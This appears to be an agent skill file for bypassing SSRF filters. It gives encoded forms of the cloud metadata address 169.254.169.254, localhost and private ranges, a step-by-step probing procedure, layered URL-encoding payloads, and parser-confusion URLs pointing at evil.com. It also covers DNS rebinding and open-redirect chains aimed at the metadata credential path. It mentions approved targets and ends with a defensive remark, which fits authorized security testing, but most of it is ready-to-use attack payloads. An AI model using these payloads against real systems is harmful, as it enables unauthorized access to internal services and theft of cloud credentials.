---
name: ssrf-ip-filter-bypass
description: Bypass IP-based SSRF filters using hex/octal/decimal encoding of blocked addresses. Use when SSRF endpoint has string-based IP validation blocking cloud metadata or internal ranges.
---

# SSRF IP Filter Bypass via Address Encoding

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## Pattern
- SSRF endpoint exists but blocks known internal IPs (169.254.169.254, 127.0.0.1, 10.x, 172.16.x)
- Filter is string/regex-based (not post-resolution IP comparison)
- OS network stack resolves encoded IPs to their real addresses

## Core Technique
Encode blocked IP addresses in alternative representations that bypass string filters but resolve identically at the network layer.

### AWS Metadata (169.254.169.254) — All Variants

| Variant | Value | Bypasses |
|---|---|---|
| First octet hex | `0xa9.254.169.254` | `^169\.` regex filters |
| All octets hex | `0xa9.0xfe.0xa9.0xfe` | Any dotted-decimal regex |
| Full hex integer | `0xA9FEA9FE` | Dotted-notation filters |
| Decimal integer | `2852039166` | Dotted-notation filters |
| Octal | `0251.0376.0251.0376` | Decimal-only filters |
| Mixed | `0xa9.254.0xa9.254` | Partial regex filters |
| IPv6-mapped | `[::ffff:a9fe:a9fe]` | IPv4-only filters |
| IPv6 shorthand | `[::ffff:169.254.169.254]` | IPv4-only filters |

### Localhost (127.0.0.1) — All Variants

| Variant | Value | Bypasses |
|---|---|---|
| Hex | `0x7f.0.0.1` | `^127\.` regex |
| Decimal integer | `2130706433` | Dotted-notation |
| Octal | `0177.0.0.1` | Decimal filters |
| Full hex | `0x7f000001` | All dotted filters |
| IPv6 | `[::1]` | IPv4 filters |
| IPv6-mapped | `[::ffff:7f00:1]` | IPv4 filters |
| Zero-padded | `127.000.000.001` | Exact match filters |

### Internal Ranges (10.x, 172.16.x, 192.168.x)

Apply same encoding strategy — hex first octet is usually sufficient:
- `10.0.0.1` → `0xa.0.0.1`
- `172.16.0.1` → `0xac.16.0.1`
- `192.168.1.1` → `0xc0.168.1.1`

## Testing Procedure

### 1. Confirm the SSRF primitive

Submit a unique URL on an approved callback endpoint through the target's fetch parameter. Confirm a server-side request from the callback evidence; a browser-side redirect is a different behavior.

Example target request:

```http
GET /fetch?url=http%3A%2F%2Fcontrolled.example%2Fprobe-marker HTTP/1.1
Host: target.example
```

### 2. Establish the blocked control

Submit the direct representation of the approved internal test address through the same parameter. Capture the target's rejection behavior and compare it with a known reachable allowed destination.

### 3. Vary the address representation

Keep the scheme, port, path, authentication, and all other inputs constant. Test first-octet hex, full hex, decimal integer, octal, and IPv6-mapped forms from the tables above. Record whether each candidate is rejected, parsed to the intended address, or produces a distinct target response.

Do not infer internal access from status alone. Verify a unique response, controlled service interaction, or other evidence tied to the destination.

### 4. Identify decoding layers

Test encoded separators one layer at a time:

| Candidate URL value | Intended comparison |
|---|---|
| `http://169%2e254%2e169%2e254/` | Encoded dots |
| `http://169%252e254%252e169%252e254/` | Dots remaining encoded after one decode |
| `http://0xa9.254.169.254%252flatest%252fmeta-data/` | Encoded path separators |
| `http://169%25252e254%25252e169%25252e254/` | An additional decoding layer |

These are values at the fetch-URL layer. Account separately for the outer query, form, or JSON encoding used to transmit that value.

### 5. Combine only verified transformations

Once a representation or decoding differential is reproducible, combine it with another mutation only when the expected parser sequence is clear. Re-run the original control so a later allowlist or network change is not mistaken for a bypass.

### 6. URL validation bypass (host/scheme/auth confusion)
When the filter validates the URL structure (allowlisted host, scheme check), not just the IP:

**Embedded credentials (userinfo):**
```
http://allowed.com@169.254.169.254/     → browser sends to 169.254.169.254, filter sees allowed.com
http://169.254.169.254@allowed.com/     → some parsers extract host as allowed.com (passes allowlist)
http://allowed.com:anything@evil.com/   → userinfo = "allowed.com:anything", host = evil.com
```

**Backslash as path separator:**
```
http://allowed.com\@169.254.169.254/    → some parsers treat \ as / (WHATWG spec converts \ to / in special schemes)
http://evil.com\allowed.com             → parser confusion on host boundary
```

**Fragment confusion:**
```
http://evil.com#@allowed.com            → filter parses host as allowed.com (after #@), actual host is evil.com
http://evil.com%23@allowed.com          → encoded # bypasses fragment-aware parsers
```

**Scheme tricks:**
```
http://169.254.169.254               → blocked
//169.254.169.254                     → scheme-relative, inherits current scheme, may bypass scheme check
http:169.254.169.254                  → scheme without // (valid per RFC, some parsers accept)
http:///169.254.169.254               → triple slash, parser confusion
```

**Hostname obfuscation:**
```
http://169.254.169.254./              → trailing dot (FQDN), bypasses string match
http://169.254.169.254%00.allowed.com → null byte truncation (legacy parsers)
http://[::ffff:169.254.169.254]/      → IPv6 brackets bypass IPv4 regex
http://0xa9fea9fe/                    → no dots at all (integer IP)
```

**DNS rebinding** (when filter resolves then fetches separately):
```
1. Register domain with TTL=0 pointing to allowed IP
2. Filter resolves → allowed IP → passes check
3. TTL expires, re-resolves → 169.254.169.254
4. Fetch hits internal IP
```
Use an approved controlled DNS zone and verify the actual answer sequence. A low TTL alone does not guarantee a second lookup: observe caching, validation-time resolution, connection-time resolution, and the final destination. Bind the evidence to the unique hostname used by this test.

**Open redirect chain** (when filter checks initial URL but follows redirects):
```
http://allowed.com/redirect?url=http://169.254.169.254/latest/meta-data/
```

## Why First-Octet Hex Specifically
Most filters regex on `^169\.254\.` or `^127\.0\.`. Encoding just the first octet (`0xa9`, `0x7f`) is the minimal mutation that breaks the most common patterns while preserving the intended numeric address for parsers that support that representation. Verify support in the actual target stack.

## Prerequisites
- SSRF endpoint with string-based IP validation (not post-resolution check)
- The target's URL parser and address-resolution path accept the representation being tested
- Target network can reach the internal IP from the server side

## Key Insight
Textual matching alone can miss alternate address representations. Inspect scheme and hostname validation, all resolved addresses, redirect handling, and the address actually used for each connection. Validation must remain tied to the connection destination so a later DNS answer cannot bypass it.
